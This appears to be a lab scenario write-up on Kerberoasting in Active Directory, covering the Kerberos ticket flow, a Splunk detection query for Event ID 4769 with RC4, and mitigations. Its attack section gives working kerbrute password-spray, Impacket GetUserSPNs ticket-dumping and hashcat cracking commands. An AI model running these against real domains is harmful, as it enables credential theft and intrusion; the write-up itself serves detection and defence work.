# Scenario 04 — Kerberoasting

Request Kerberos service tickets for accounts with an SPN, then crack them
offline to recover service-account passwords.

| | |
|---|---|
| **Technique** | Kerberoasting (SPN ticket roasting) |
| **MITRE ATT&CK** | [T1558.003](https://attack.mitre.org/techniques/T1558/003/) — Kerberoasting |
| **Target** | KDC on `ADDC01` (`192.168.10.7`), port 88 |
| **Tools** | [`kerbrute`](https://github.com/ropnop/kerbrute), Impacket `GetUserSPNs`, `hashcat` |
| **Key signal** | `EventCode=4769` service-ticket requests with RC4 encryption |

## Context

Kerberos is the default authentication protocol in AD. The flow:

1. The user sends their username + a timestamp encrypted with a key derived from
   their password to the **KDC** (on the DC).
2. The KDC returns a **TGT** (Ticket-Granting Ticket).
3. To reach a service, the user presents the TGT and asks the KDC for a **TGS**
   (service ticket) for that service's **SPN**.

The weakness: **any** authenticated user can request a TGS for **any** service
account, and part of that ticket is encrypted with the *service account's*
password hash. Request it, extract it, and crack it offline — entirely without
touching the service itself. Service accounts are prime targets because their
passwords are often old, weak, and rarely rotated.

## Attack

**1. (Recon) Validate credentials with kerbrute** — Kerberoasting needs one
valid domain account:

```bash
./kerbrute passwordspray --dc 192.168.10.7 -d myAD.local users.txt '<password>'
```

**2. Request service tickets for all SPNs** with Impacket:

```bash
impacket-GetUserSPNs myAD.local/<user>:<password> \
    -dc-ip 192.168.10.7 -request -outputfile spns.hash
```

**3. Crack offline** (hashcat mode `13100` = Kerberos TGS-REP / RC4):

```bash
hashcat -m 13100 spns.hash wordlist.txt
```

## Detection in Splunk

Kerberoasting shows up as service-ticket (TGS) requests — **Event ID 4769** —
especially with the legacy **RC4** encryption type (`0x17`), which roasting
tools prefer because it cracks faster:

```spl
index=endpoint EventCode=4769 Ticket_Encryption_Type=0x17
| stats count by Account_Name, Service_Name, Client_Address
| where count > 5
```

A single account requesting tickets for many different SPNs in a short window is
the classic pattern.

## Mitigation

- **Strong, long passwords for service accounts** (25+ chars) — makes offline
  cracking infeasible. Use **Group Managed Service Accounts (gMSA)** where
  possible (passwords are managed and auto-rotated).
- **Disable RC4** for Kerberos; require AES.
- **Least privilege** for service accounts — limit the blast radius if cracked.
- **Alert** on 4769 with RC4 and on single clients requesting many SPNs.
